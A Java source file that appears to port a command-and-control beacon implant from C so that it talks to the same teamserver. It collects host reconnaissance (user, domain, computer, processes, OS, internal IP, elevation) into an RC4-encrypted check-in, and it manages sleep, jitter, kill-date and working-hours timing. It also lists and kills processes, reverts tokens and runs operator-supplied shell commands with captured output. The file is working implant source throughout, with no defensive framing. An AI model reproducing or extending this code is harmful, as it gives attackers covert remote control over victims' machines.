import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.lang.reflect.Method;
import java.net.Inet4Address;
import java.net.InetAddress;
import java.net.NetworkInterface;
import java.nio.ByteBuffer;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Enumeration;
import java.util.List;
import java.util.Optional;
import java.util.TimeZone;

/**
 * Agent.java - the process / system facts the beat and the built-in commands need.
 *
 * Field order and widths follow src_beacon/beacon/Agent.cpp (BuildBeat) and
 * AgentInfo.cpp, so the teamserver parses a Java agent exactly like the C one.
 * The Java 9+ ProcessHandle API is reached reflectively, which keeps the whole
 * agent compilable with 'javac --release 8'.
 */
final class Agent {

	private Agent() {}

	/// beat

	/**
	 * BuildBeat(): BIG-endian fields, then RC4 with the profile key.
	 * The server strips the first 8 bytes (agent_type, agent_id) before CreateAgent.
	 */
	static byte[] buildBeat(Profile profile, byte[] sessionKey, long agentId) {
		int arch64 = is64() ? 1 : 0;
		int sys64 = (is64() || is64Os()) ? 1 : 0;
		int elevated = isElevated() ? 1 : 0;
		int server = isServer() ? 1 : 0;
		int flag = ((server & 1) << 3) | ((elevated & 1) << 2) | ((sys64 & 1) << 1) | (arch64 & 1);

		int[] os = osVersion();

		Packer beat = new Packer();
		beat.put32(profile.agentType);
		beat.put32(agentId);
		beat.put32(profile.sleepDelay);
		beat.put32(profile.jitterDelay);
		beat.put32(profile.killDate);
		beat.put32(profile.workingTime);
		beat.put16(65001);                       // GetACP()
		beat.put16(65001);                       // GetOEMCP()
		beat.put8(gmtOffset());
		beat.put16(pid());
		beat.put16((int) Thread.currentThread().getId());
		beat.put32(os[2]);                       // build number
		beat.put8(os[0]);                        // major version
		beat.put8(os[1]);                        // minor version
		beat.put32(internalIp());
		beat.put8(flag);
		beat.putBytes(sessionKey);
		beat.putString(domain());
		beat.putString(computer());
		beat.putString(userName());
		beat.putString(processName());
		return Crypt.rc4(profile.encryptKey, beat.toByteArray());
	}

	/// WaitMaskWithEvent()

	/**
	 * Agent::GetWorkingSleep(): seconds until the configured working window opens,
	 * or 0 when the window is not set / we are already inside it.
	 */
	static int workingSleep(int workingTime) {
		if (workingTime == 0) return 0;
		int endM = (workingTime >>> 0) % 64;
		int endH = (workingTime >>> 8) % 64;
		int startM = (workingTime >>> 16) % 64;
		int startH = (workingTime >>> 24) % 64;

		java.util.Calendar c = java.util.Calendar.getInstance();
		int hour = c.get(java.util.Calendar.HOUR_OF_DAY);
		int minute = c.get(java.util.Calendar.MINUTE);
		int second = c.get(java.util.Calendar.SECOND);

		int n;
		if (hour < startH) {
			n = (startH - hour) * 60 + (startM - minute);
		} else if (endH < hour) {
			n = (23 - hour) * 60 + (60 - minute);
			n += startH * 60 + startM;
		} else if (hour == startH && minute < startM) {
			n = startM - minute;
		} else if (hour == endH && endM <= minute) {
			n = 23 * 60 + (60 + startM - minute);
		} else {
			return 0;
		}
		return n * 60 - second;
	}

	static long sleepMillis(int workingTime, int sleepDelay, int jitter, java.util.Random rnd) {
		long ms = 0;
		if (workingTime != 0) {
			ms = workingTime * 1000L;
		} else if (sleepDelay != 0) {
			ms = sleepDelay * 1000L;
			if (jitter != 0) {
				long min = (long) sleepDelay * jitter / 100;
				if (min != 0) {
					long delta = (rnd.nextLong() & 0x7fffffffL) % min;
					if (delta < ms) ms -= delta;
				}
			}
		}
		return ms;
	}

	/// identity

	static String domain() {
		String d = System.getenv("USERDOMAIN");
		if (d == null || d.isEmpty()) d = System.getenv("COMPUTERNAME");
		return d == null ? "" : d;
	}

	static String computer() {
		try {
			String h = InetAddress.getLocalHost().getHostName();
			if (h != null && !h.isEmpty()) return h;
		} catch (Exception ignored) {}
		String c = System.getenv("COMPUTERNAME");
		return c == null ? "" : c;
	}

	static String userName() {
		String u = System.getProperty("user.name");
		return u == null ? "" : u;
	}

	static String processName() {
		try {
			Class<?> ph = Class.forName("java.lang.ProcessHandle");
			Class<?> inf = Class.forName("java.lang.ProcessHandle$Info");
			Object self = ph.getMethod("current").invoke(null);
			Object info = ph.getMethod("info").invoke(self);
			Optional<?> cmd = (Optional<?>) inf.getMethod("command").invoke(info);
			if (cmd.isPresent()) {
				// GetModuleBaseNameA(): only the file name of the executable
				String s = String.valueOf(cmd.get());
				int slash = s.lastIndexOf('/');
				if (slash < 0) slash = s.lastIndexOf('\\');
				return slash < 0 ? s : s.substring(slash + 1);
			}
		} catch (Throwable ignored) {}
		String n = System.getProperty("sun.java.command");
		if (n == null || n.isEmpty()) return "java";
		int sp = n.indexOf(' ');
		return sp < 0 ? n : n.substring(0, sp);
	}

	static int pid() {
		try {
			Class<?> ph = Class.forName("java.lang.ProcessHandle");
			Object self = ph.getMethod("current").invoke(null);
			return ((Number) ph.getMethod("pid").invoke(self)).intValue();
		} catch (Throwable ignored) {}
		String name = java.lang.management.ManagementFactory.getRuntimeMXBean().getName();
		int at = name.indexOf('@');
		try {
			return at > 0 ? Integer.parseInt(name.substring(0, at)) : 0;
		} catch (Exception e) {
			return 0;
		}
	}

	static boolean isElevated() {
		Boolean b = isElevatedBoxed();
		return b == null || b.booleanValue();
	}

	/** TokenElevation via the FFM API; null when the API is not available. */
	static Boolean isElevatedBoxed() {
		if (!Pic.isAvailable()) return null;
		try {
			Object token = Pic.allocate(8);
			Object cb = Pic.allocate(8);
			Object elev = Pic.allocate(8);
			Object current = Pic.call("kernel32", "GetCurrentProcess", new Object[0], Pic.ADDRESS, new Object[0]);
			Object r = Pic.call("advapi32", "OpenProcessToken",
					new Object[]{Pic.ADDRESS, Pic.JAVA_INT, Pic.ADDRESS}, Pic.JAVA_INT,
					new Object[]{current, Integer.valueOf(8), token});
			if (!(r instanceof Number) || ((Number) r).intValue() == 0) return null;
			long handle = Pic.buffer(token, 8).getLong(0);
			Object ok = Pic.call("advapi32", "GetTokenInformation",
					new Object[]{Pic.ADDRESS, Pic.JAVA_INT, Pic.ADDRESS, Pic.JAVA_INT, Pic.ADDRESS}, Pic.JAVA_INT,
					new Object[]{Long.valueOf(handle), Integer.valueOf(20), elev, Integer.valueOf(4), cb});
			boolean elevated = ok instanceof Number && ((Number) ok).intValue() != 0
					&& Pic.buffer(elev, 4).getInt(0) != 0;
			Pic.call("kernel32", "CloseHandle", new Object[]{Pic.ADDRESS}, Pic.JAVA_INT,
					new Object[]{Long.valueOf(handle)});
			return Boolean.valueOf(elevated);
		} catch (Throwable t) {
			return null;
		}
	}

	/// processes

	/** PsList(): {pid(word), ppid(word), session(word), arch64, elevated, domain, user, name} each. */
	static int listProcesses(Packer out) {
		List<long[]> ids = new ArrayList<long[]>();
		List<String[]> texts = new ArrayList<String[]>();
		int self = pid();
		try {
			// the runtime classes are package-private, so look the methods up on the interfaces
			Class<?> ph = Class.forName("java.lang.ProcessHandle");
			Class<?> inf = Class.forName("java.lang.ProcessHandle$Info");
			Object mPid = ph.getMethod("pid");
			Object mParent = ph.getMethod("parent");
			Object mInfo = ph.getMethod("info");
			Object mCommand = inf.getMethod("command");
			Object mUser = inf.getMethod("user");
			Object stream = ph.getMethod("allProcesses").invoke(null);
			((java.util.stream.Stream<?>) stream).forEach(handle -> {
				try {
					long pid = ((Number) invoke(mPid, handle)).longValue();
					long ppid = 0;
					Optional<?> parent = (Optional<?>) invoke(mParent, handle);
					if (parent.isPresent())
						ppid = ((Number) invoke(mPid, parent.get())).longValue();
					Object info = invoke(mInfo, handle);
					String name = optString(invoke(mCommand, info));
					String user = optString(invoke(mUser, info));
					synchronized (ids) {
						ids.add(new long[]{pid, ppid, pid == self ? 1 : 0});
						texts.add(new String[]{name, user});
					}
				} catch (Throwable ignored) {}
			});
		} catch (Throwable ignored) {}

		// the caller already packed the count placeholder (C: indexCount)
		int arch64 = is64() ? 1 : 0;
		int elevated = isElevated() ? 1 : 0;
		for (int i = 0; i < ids.size(); i++) {
			long[] n = ids.get(i);
			String[] t = texts.get(i);
			out.put16((int) n[0]);
			out.put16((int) n[1]);
			out.put16((int) n[2]);
			out.put8(arch64);
			out.put8(elevated);
			out.putString(domain());
			out.putString(t[1] == null ? "" : t[1]);
			out.putString(t[0] == null ? "" : t[0]);
		}
		return ids.size();
	}

	private static Object invoke(Object method, Object target) throws Exception {
		return ((Method) method).invoke(target);
	}

	private static String optString(Object optional) {
		if (!(optional instanceof Optional)) return "";
		Optional<?> v = (Optional<?>) optional;
		return v.isPresent() ? String.valueOf(v.get()) : "";
	}

	static boolean killProcess(long pid) {
		try {
			Class<?> ph = Class.forName("java.lang.ProcessHandle");
			Object handle = ph.getMethod("of", long.class).invoke(null, Long.valueOf(pid));
			if (handle == null) return false;
			ph.getMethod("destroy").invoke(handle);
			return true;
		} catch (Throwable t) {
			return false;
		}
	}

	/// token

	/** BeaconRevertToken(): RevertToSelf plus the stored token is dropped. */
	static void revToSelf() {
		Pic.revert();
	}

	/// process jobs (BeaconSpawnTemporaryProcess / shell)

	static int runProcess(byte[] progArgs, Commands.Job job) {
		return start(progArgs, job, false);
	}

	static int startShell(byte[] progArgs, Commands.Job job) {
		return start(progArgs, job, true);
	}

	private static int start(byte[] progArgs, Commands.Job job, boolean shell) {
		List<String> argv = tokenize(progArgs);
		if (argv.isEmpty()) return 0;
		try {
			ProcessBuilder pb = new ProcessBuilder(argv);
			pb.redirectErrorStream(true);
			Process p = pb.start();
			job.handle = p;
			job.stdin = p.getOutputStream();
			job.stdout = p.getInputStream();
			if (job.captures || shell) pump(job);
			Object pid = p.getClass().getMethod("pid").invoke(p);
			return pid instanceof Number ? ((Number) pid).intValue() : 0;
		} catch (Throwable t) {
			return 0;
		}
	}

	private static void pump(final Commands.Job job) {
		final InputStream is = (InputStream) job.stdout;
		Thread t = new Thread(new Runnable() {
			public void run() {
				byte[] tmp = new byte[4096];
				try {
					int n;
					while ((n = is.read(tmp)) > 0) {
						synchronized (job.bytes) {
							job.bytes.write(tmp, 0, n);
						}
					}
				} catch (Exception ignored) {}
			}
		}, "ax-job-" + job.jobId);
		t.setDaemon(true);
		t.start();
	}

	static void writeShell(Commands.Job job, byte[] data) {
		if (job == null || !(job.stdin instanceof OutputStream)) return;
		try {
			OutputStream os = (OutputStream) job.stdin;
			if (data != null) os.write(data);
			os.write('\n');
			os.flush();
		} catch (Exception ignored) {}
	}

	static boolean jobFinished(Commands.Job job) {
		if (!(job.handle instanceof Process)) return true;
		Process p = (Process) job.handle;
		try {
			if (p.getClass().getMethod("isAlive").invoke(p) == Boolean.FALSE) {
				job.lastError = p.exitValue();
				return true;
			}
			return false;
		} catch (Throwable t) {
			return true;
		}
	}

	static void closeJob(Commands.Job job) {
		if (job.handle instanceof Process) {
			try { ((Process) job.handle).destroy(); } catch (Exception ignored) {}
		}
	}

	/// helpers

	private static List<String> tokenize(byte[] progArgs) {
		List<String> argv = new ArrayList<String>();
		if (progArgs == null) return argv;
		String s = new String(progArgs, StandardCharsets.UTF_8);
		int at = s.indexOf('\0');
		if (at >= 0) s = s.substring(0, at);
		for (String part : s.split(" ")) {
			if (part.length() > 0) argv.add(part);
		}
		return argv;
	}

	private static boolean is64() {
		String a = System.getProperty("os.arch", "");
		return a.contains("64");
	}

	private static boolean is64Os() {
		String a = System.getenv("PROCESSOR_ARCHITECTURE");
		if (a == null) a = System.getenv("PROCESSOR_ARCHITEW6432");
		return a != null && a.contains("64");
	}

	private static boolean isServer() {
		String n = System.getProperty("os.name", "");
		return n.contains("Server");
	}

	/** os.version -> {major, minor, build}; the C reads OSVERSIONINFOEXW. */
	private static int[] osVersion() {
		int[] v = new int[]{0, 0, 0};
		String s = System.getProperty("os.version", "");
		String[] parts = s.split("\\.");
		for (int i = 0; i < parts.length && i < 3; i++) {
			try {
				v[i] = Integer.parseInt(parts[i].trim());
			} catch (NumberFormatException ignored) {}
		}
		return v;
	}

	private static int gmtOffset() {
		// getOffset() is in milliseconds; the C returns Bias / (-60) => hours east of UTC
		int minutes = TimeZone.getDefault().getOffset(System.currentTimeMillis()) / 3600000;
		return minutes;
	}

	/**
	 * GetInternalIpLong(): the first site-local IPv4, written the way the C
	 * Packer does with RtlIpv4StringToAddressA(..., FALSE, ...) + Pack32.
	 */
	private static long internalIp() {
		try {
			Enumeration<NetworkInterface> nics = NetworkInterface.getNetworkInterfaces();
			while (nics != null && nics.hasMoreElements()) {
				NetworkInterface nic = nics.nextElement();
				if (!nic.isUp() || nic.isLoopback()) continue;
				Enumeration<InetAddress> addrs = nic.getInetAddresses();
				while (addrs.hasMoreElements()) {
					InetAddress a = addrs.nextElement();
					if (!(a instanceof Inet4Address)) continue;
					byte[] b = a.getAddress();
					if (b.length != 4) continue;
					return ((b[3] & 0xFFL) << 24) | ((b[2] & 0xFFL) << 16) | ((b[1] & 0xFFL) << 8) | (b[0] & 0xFFL);
				}
			}
		} catch (Exception ignored) {}
		return 0;
	}

	static byte[] drain(ByteArrayOutputStream bos) {
		synchronized (bos) {
			byte[] out = bos.toByteArray();
			bos.reset();
			return out;
		}
	}
}
